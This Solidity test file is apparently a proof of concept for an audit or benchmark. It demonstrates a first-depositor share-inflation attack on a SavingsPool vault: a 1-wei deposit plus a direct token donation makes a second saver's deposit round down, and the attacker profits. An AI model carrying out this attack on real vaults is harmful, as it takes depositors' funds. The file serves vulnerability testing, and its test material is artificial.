// SPDX-License-Identifier: Apache-2.0
// Proves: first-deposit
pragma solidity 0.8.35;
import {SavingsPool, IToken} from "../src/Target.sol";

contract TestToken is IToken {
    mapping(address => uint256) public balanceOf;
    function give(address to, uint256 amount) external { balanceOf[to] += amount; }
    function transfer(address to, uint256 amount) external returns (bool) { balanceOf[msg.sender] -= amount; balanceOf[to] += amount; return true; }
    function transferFrom(address from, address to, uint256 amount) external returns (bool) { balanceOf[from] -= amount; balanceOf[to] += amount; return true; }
}

contract Saver {
    function put(SavingsPool p, uint256 amount) external returns (uint256) { return p.join(amount); }
    function get(SavingsPool p, uint256 units) external { p.leave(units); }
    function send(IToken t, address to, uint256 amount) external { t.transfer(to, amount); }
}

contract Proof {
    function test_first_saver_takes_money_from_the_second() external {
        TestToken token = new TestToken();
        SavingsPool pool = new SavingsPool(token);
        Saver first = new Saver();
        Saver second = new Saver();
        token.give(address(first), 10 ether);
        token.give(address(second), 1 ether);
        uint256 units = first.put(pool, 1);
        first.send(token, address(pool), 2 ether);
        uint256 got = second.put(pool, 1 ether);
        first.get(pool, units);
        if (got > 0) second.get(pool, got);
        require(token.balanceOf(address(first)) > 10 ether, "the attacker made no profit");
        require(token.balanceOf(address(second)) < 0.9 ether, "the second saver lost little or nothing");
    }
}
